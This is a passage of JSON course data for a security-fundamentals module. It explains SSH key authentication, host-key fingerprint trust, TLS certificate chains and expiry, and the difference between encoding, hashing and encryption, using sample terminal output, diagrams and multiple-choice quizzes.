            "body": "$ ssh-keygen -t ed25519 -f ~/.ssh/db01_key -N ''\nGenerating public/private ed25519 key pair.\n$ ssh-keygen -y -f ~/.ssh/db01_key        <span class=\"cm\"># derive the public half</span>\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB... deploy@workstation\n$ ssh -i ~/.ssh/db01_key deploy@db01\n<span class=\"hl\">The authenticity of host 'db01' can't be established. ED25519 key fingerprint is SHA256:t3F+...</span>\nAre you sure you want to continue connecting (yes/no)?",
            "notes": "<p><span class=\"an\">Read</span>Two key checks in one transcript: the client proves itself to the server by signing a challenge with the <strong>private</strong> key, which is never transmitted. Meanwhile the server presents an ed25519 host key the client has never seen: the prompt asks you to trust an unseen fingerprint, and accepting it blindly is the known weakness (TOFU) a man-in-the-middle exploits.</p>"
          },
          "diagram": {
            "title": "Agreeing on a secret without sending it",
            "svg": "<svg viewBox=\"0 0 720 180\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"60\" width=\"170\" height=\"56\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"125\" y=\"84\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">deploy@workstation</text><text x=\"125\" y=\"102\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">private key stays here</text><rect x=\"510\" y=\"60\" width=\"170\" height=\"56\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"595\" y=\"84\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">db01</text><text x=\"595\" y=\"102\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">host key + challenge</text><line x1=\"210\" y1=\"80\" x2=\"510\" y2=\"80\" stroke=\"hsl(142 76% 36%)\"/><polygon points=\"510,80 500,75 500,85\" fill=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"70\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"13\">public halves + signatures only</text><rect x=\"250\" y=\"120\" width=\"220\" height=\"40\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"145\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">both sides derive the same session key</text></svg>"
          },
          "recall": "Public key = share freely (.pub). Private key = never leaves your machine (chmod 600). Asymmetric solves key exchange and signing; symmetric encrypts the bulk data.",
          "quiz": [
            {
              "q": "The artifact derives the public key from the private key using 'ssh-keygen -y'. Can you do the reverse and derive the private key from the public key?",
              "o": [
                "Yes, by passing the -r flag to ssh-keygen",
                "No: computing the private key from the public key is mathematically infeasible",
                "Yes, if you know the server's IP address",
                "Only for Ed25519 keys, not RSA keys"
              ],
              "a": 1,
              "why": "Asymmetric crypto relies on one-way math: going from private to public is easy, while going backwards is infeasible.",
              "d": {
                "0": "No tool or flag can reverse a secure public key back into its private key.",
                "2": "An IP address has no mathematical link to an SSH key pair.",
                "3": "Both RSA and Ed25519 are designed so the private key cannot be derived from the public key."
              }
            },
            {
              "q": "On hotel Wi-Fi, a teammate types 'yes' to an unknown SSH host key fingerprint without verifying it. What risk did they accept?",
              "o": [
                "Their private key was immediately emailed to the hotel",
                "A Man-in-the-Middle attacker presenting a fake host key could be silently trusted",
                "SSH automatically downgraded to unencrypted Telnet",
                "The server's firewall will ban their IP"
              ],
              "a": 1,
              "why": "The host key fingerprint is how you verify you are talking to the real server and not an attacker intercepting the connection.",
              "d": {
                "0": "SSH does not send your private key over the wire, even to a rogue server.",
                "2": "SSH never downgrades to Telnet.",
                "3": "Accepting a fingerprint is a client-side trust decision and does not trigger a server firewall ban."
              }
            },
            {
              "q": "Why does SSH key authentication protect better against stolen login sessions than password authentication?",
              "o": [
                "SSH keys are shorter than passwords",
                "The private key never crosses the network, so capturing the login gives an attacker nothing reusable",
                "Servers cannot store password hashes on Linux",
                "Passwords only work on port 2222"
              ],
              "a": 1,
              "why": "With SSH keys, your client signs a one-time challenge locally using the private key; the secret itself never leaves your machine.",
              "d": {
                "0": "Cryptographic keys are much longer and higher-entropy than passwords.",
                "2": "Linux stores password hashes in /etc/shadow, so storage is not the reason.",
                "3": "Port numbers do not determine whether passwords or keys work."
              }
            },
            {
              "q": "deploy's authorized_keys on db01 holds the team's public key, and the private key stays on a workstation. If an attacker captures the raw SSH handshake on the wire, what reusable credential did they steal?",
              "o": [
                "The private key",
                "Nothing reusable for key auth: the private key never crossed the wire, and the signed challenge was one-time",
                "The root password hash from /etc/shadow",
                "The server's authorized_keys file"
              ],
              "a": 1,
              "why": "Because the private key never leaves the workstation and each login signs a fresh session challenge, captured handshake packets cannot be replayed.",
              "d": {
                "0": "The private key stays strictly on the client machine.",
                "2": "/etc/shadow is never transmitted during an SSH handshake.",
                "3": "Even if someone had the public key from authorized_keys, a public key cannot be used to authenticate."
              }
            }
          ]
        },
        {
          "id": "pki",
          "title": "PKI, certificates & TLS basics",
          "mins": 12,
          "puzzle": {
            "q": "When you visit your bank's website, your browser shows a padlock and trusts the site automatically, even though you have never met the bank's IT team in person. How does your browser know the site is really your bank and not an impostor?",
            "hint": "Think about how a border officer trusts a passport issued by another country.",
            "answer": "Your browser trusts a built-in list of Certificate Authorities (like passport offices) that verify who owns a domain and digitally sign the website's certificate."
          },
          "analogy": {
            "model": "Think of a TLS certificate like a passport at border control: your name and photo are the domain and public key, the government seal is the trusted CA signature, and the expiration date is the 'Not after' field.",
            "breaks": "If a passport expires, it does not mean someone stole your identity, just that the document is no longer valid. Still, browsers must refuse expired certs because a stolen old cert could otherwise be abused forever."
          },
          "practice": {
            "worked": "Look at the artifact's openssl s_client output: today is May 12 2026, and the certificate shows 'Not after: Apr 2 2026' and 'Verification error: certificate has expired'. Step 1: The CA (Let's Encrypt R3) is trusted. Step 2: The date check failed six weeks ago. Fix: renew and reload the TLS certificate (and automate renewal).",
            "step2": "A developer suggests, 'Just self-sign a new cert for shop.example.com to make the warning go away.' Why will that fail for real visitors?",
            "step2sol": "Browsers only trust certificates signed by a trusted CA in their trust store. A self-signed certificate is just the server vouching for itself, so browsers still show a security warning.",
            "step3": "Look at why the monitoring script failed when it ran 'grep -q Verification'. What exact string should it check for instead?",
            "step3sol": "It should check for 'Verification: OK' (and also check certificate expiry dates with openssl x509 -checkend so it alerts weeks before expiration).",
            "blank": "List the three things a browser checks on a website's TLS certificate before showing the padlock, in one short bullet each."
          },
          "critique": {
            "brief": "Someone wrote a shell script to alert if shop.example.com's TLS certificate breaks. Spot the logic bug.",
            "code": "# cert-expiry-check.sh\nif openssl s_client -connect shop.example.com:443 </dev/null 2>/dev/null |\n   grep -q 'Verification'; then\n  echo OK\nelse\n  echo ALERT\nfi",
            "fix": "When a certificate expires, OpenSSL prints 'Verification error: certificate has expired', which still contains the word 'Verification' and makes the script print OK! Fix: match the exact line 'Verification: OK' (and add a date check with openssl x509 -checkend 1209600 to warn 14 days before expiry)."
          },
          "intro": "<p>How does your browser know <code>shop.example.com</code> is really the shop and not an imposter? Through <strong>PKI</strong> (Public Key Infrastructure): trusted <strong>Certificate Authorities (CAs)</strong> digitally sign <strong>TLS certificates</strong> that bind a domain name to a public key, with a strict expiration date. Checking a cert with <code>openssl s_client</code> quickly reveals expired or untrusted chains.</p>",
          "explain": "<div class=\"explain\"><h4>How a browser trusts a website (Chain of Trust)</h4><ol><li>The site sends its <strong>leaf certificate</strong> (issued for <code>shop.example.com</code>) plus any <strong>intermediate CA</strong> certificates.</li><li>Your browser checks whether the chain leads up to a <strong>Root CA</strong> already built into your OS/browser trust store (like Let's Encrypt or DigiCert).</li><li>Your browser also checks three things: the <strong>domain name</strong> matches (in the SAN/CN field), the current date is within <strong>Not before / Not after</strong>, and the certificate has not been <strong>revoked</strong>.</li></ol><h4>Why self-signed certificates trigger warnings</h4><p>Anyone can generate a self-signed certificate claiming to be <code>shop.example.com</code>. Because no trusted CA signed it, browsers cannot verify who created it and block the connection with a warning.</p><h4>Common traps</h4><ul><li>A valid DNS record and a valid TLS certificate are two different checks. DNS gives you an IP; TLS proves the server owns the domain's private key.</li><li>If a site 'works internally' but browsers warn externally, internal clients are often skipping certificate verification rather than seeing a valid cert.</li></ul></div>",
          "simple": {
            "title": "Chain of vouching",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">CA ROOT</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">CERTIFICATE</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">CLIENT</text></svg>"
          },
          "artifact": {
            "caption": "openssl s_client -connect shop.example.com:443 -brief",
            "type": "terminal",
            "body": "$ date\nTue May 12 09:00:00 UTC 2026\n$ openssl s_client -connect shop.example.com:443 -brief &lt;/dev/null\nCONNECTION ESTABLISHED\nProtocol version: TLSv1.3\nCiphersuite: TLS_AES_256_GCM_SHA384\nPeer certificate:\n subject  CN=shop.example.com\n issuer   CN=R3, O=Let's Encrypt\n<span class=\"err\"> Not after: Apr  2 12:00:00 2026 GMT</span>\n<span class=\"hl\"> Verification error: certificate has expired</span>",
            "notes": "<p><span class=\"an\">Read</span>The chain itself is healthy: Let's Encrypt's R3 issued it and TLS 1.3 negotiated cleanly: but <strong>Not after</strong> is six weeks past today's date, so verification fails. Expiry is the single most common TLS outage, which is why automated renewal (ACME) exists.</p>"
          },
          "recall": "PKI binds a domain to a public key via a trusted CA chain. Browsers check: trusted CA, matching domain, valid dates, and not revoked.",
          "quiz": [
            {
              "q": "Browsers block shop.example.com with a certificate error. Based on the artifact (today is May 12, 2026), what is the exact fault?",
              "o": [
                "TLS 1.3 is not supported by modern browsers",
                "The certificate expired on Apr 2, 2026 (six weeks ago) and needs renewal",
                "Let's Encrypt is not a real Certificate Authority",
                "Port 443 is closed on the server"
              ],
              "a": 1,
              "why": "The artifact explicitly shows 'Not after: Apr 2 2026' and 'Verification error: certificate has expired'.",
              "d": {
                "0": "TLS 1.3 is the current modern standard supported by all major browsers.",
                "2": "Let's Encrypt (R3) is a widely trusted public CA.",
                "3": "The artifact says 'CONNECTION ESTABLISHED', proving port 443 is open."
              }
            },
            {
              "q": "A developer says, 'Let's just self-sign the certificate so the browser warning goes away.' Why does that not work?",
              "o": [
                "Self-signed certificates cannot use TLS 1.3",
                "Browsers trust Certificate Authorities in their trust store, not a server vouching for itself",
                "Self-signed certificates expire after 24 hours",
                "Self-signed certificates disable encryption completely"
              ],
              "a": 1,
              "why": "Without a signature from a trusted CA, a visitor's browser has no way to tell a real server from an attacker's fake server.",
              "d": {
                "0": "Self-signed certs can speak TLS 1.3; the issue is trust, not protocol version.",
                "2": "You can set any expiry date on a self-signed cert, yet browsers still untrust it.",
                "3": "Self-signed certs still encrypt traffic, but they fail authentication so MitM attackers can intercept it."
              }
            },
            {
              "q": "Why did the monitoring script report 'OK' even after the certificate expired?",
              "o": [
                "OpenSSL caches old certificates for 60 days",
                "It grepped for 'Verification', which also matches 'Verification error: certificate has expired'",
                "The script connected to port 80 instead of port 443",
                "It forgot to check the cipher suite strength"
              ],
              "a": 1,
              "why": "Searching for the broad word 'Verification' matches both success ('Verification: OK') and failure ('Verification error: ...').",
              "d": {
                "0": "openssl s_client makes a live connection and does not cache old certs.",
                "2": "The script explicitly connects to shop.example.com:443.",
                "3": "Cipher suite strength was fine (TLS_AES_256_GCM_SHA384); the bug was the overly broad grep pattern."
              }
            },
            {
              "q": "A developer says, 'The cert says CN=shop.example.com and DNS points shop.example.com to this IP, so why do we need a CA?' What are they missing?",
              "o": [
                "DNS cannot resolve subdomains like shop.example.com",
                "Anyone can write any CN into a self-signed cert, and standard DNS is not cryptographic proof of identity; the CA verifies domain ownership",
                "CAs are only needed to speed up HTTPS loading",
                "Browsers ignore DNS completely when using HTTPS"
              ],
              "a": 1,
              "why": "Anyone can create a fake certificate with CN=shop.example.com, and DNS can be spoofed. A trusted CA independently verifies domain control before signing.",
              "d": {
                "0": "DNS resolves subdomains routinely.",
                "2": "CAs provide trust verification, not connection speed.",
                "3": "Browsers still use DNS first to find the server's IP address."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "A config file stores DB_PASSWORD=c2VjcmV0cGFzczE= with the comment 'encrypted'. What should your security review say?",
          "o": [
            "Approved: Base64 cannot be reversed without a secret key",
            "Fail: Base64 is encoding, not encryption; anyone who reads the config can decode the password instantly",
            "Approved: it is a one-way SHA-256 hash",
            "Only needs a salt added to Base64 to be safe"
          ],
          "a": 1,
          "why": "Base64 is plain encoding with zero secrecy. Real secrets belong in a secrets manager or encrypted with a protected key.",
          "d": {
            "0": "Base64 uses no key at all and decodes back to plaintext in one command.",
            "2": "Base64 is reversible encoding, not a one-way hash.",
            "3": "Adding a salt to Base64 still leaves it completely reversible without a key."
          }
        },
        {
          "q": "You encrypt note.txt with OpenSSL (-aes-256-cbc -pbkdf2 -salt) using passphrase 'spring-meadow-7'. What happens if you run the exact same command again?",
          "o": [
            "The output file is byte-for-byte identical",
            "The output ciphertext is different because OpenSSL generates a fresh random salt each run",
            "The SHA-256 hash of note.txt changes",
            "OpenSSL refuses to encrypt the same file twice"
          ],
          "a": 1,
          "why": "The -salt flag generates new random salt bytes on every run, so the derived key/IV and output ciphertext are always unique.",
          "d": {
            "0": "With -salt enabled, identical inputs intentionally produce different ciphertexts.",
            "2": "Encrypting note.txt into note.enc does not modify the original note.txt file.",
            "3": "OpenSSL happily encrypts the same input as many times as you ask."
          }
        },
        {
          "q": "During an outage, a teammate connects to db01 via SSH, sees a changed host key fingerprint warning, and accepts it without verifying. What is the risk?",
          "o": [
            "SSH automatically emails their private key to the server",
            "They may have just trusted a Man-in-the-Middle attacker pretending to be db01",
            "SSH permanently deletes the known_hosts file",
            "Ed25519 host keys change on every reboot, so this is normal"
          ],
          "a": 1,
          "why": "A changed host key means either the server was rebuilt or someone is intercepting your connection. Always verify out-of-band before trusting it.",
          "d": {
            "0": "SSH never transmits your private key over the network.",
            "2": "Accepting a new key updates or adds an entry; it does not wipe known_hosts.",
            "3": "Server host keys stay the same across reboots unless regenerated or the server is rebuilt."
          }
        },
        {
          "q": "shop.example.com's TLS certificate expired on Apr 2, 2026 (today is May 12, 2026). Management asks why internal scripts still work while public browsers show a warning.",
          "o": [
            "Internal browsers ignore the system clock",
            "Internal scripts are likely skipping certificate verification, while public browsers strictly enforce the expiration date",
            "Let's Encrypt only checks expiry on external IPs",
            "TLS 1.3 only works externally"
          ],
          "a": 1,
          "why": "An expired certificate fails any client that verifies it. When internal tools still work, they are usually running with verification disabled (like curl -k).",
          "d": {
            "0": "Browsers always check expiry against the system clock unless verification is bypassed.",
            "2": "The certificate's 'Not after' date is inside the cert itself and applies everywhere.",
            "3": "TLS 1.3 works identically on internal and external networks."
          }
        },
        {
          "q": "Which one-line rule correctly separates the three outputs from this module (Base64, SHA-256, and AES note.enc)?",
          "o": [
            "All three are one-way; only their lengths differ",
            "Base64 = anyone reverses; SHA-256 = one-way fingerprint; AES note.enc = key required to reverse",
            "Base64 = one-way; SHA-256 = key required; AES note.enc = anyone reverses",
            "All three are encryption algorithms with different key sizes"
          ],
          "a": 1,
          "why": "Encoding is open formatting, hashing is one-way integrity, and encryption is secret-key confidentiality.",
          "d": {
            "0": "Only SHA-256 is one-way; Base64 and AES are both reversible.",
            "2": "This swaps the three definitions.",
            "3": "Only AES is encryption; Base64 is encoding and SHA-256 is hashing."
          }
        }
      ]
    }
  ]
});
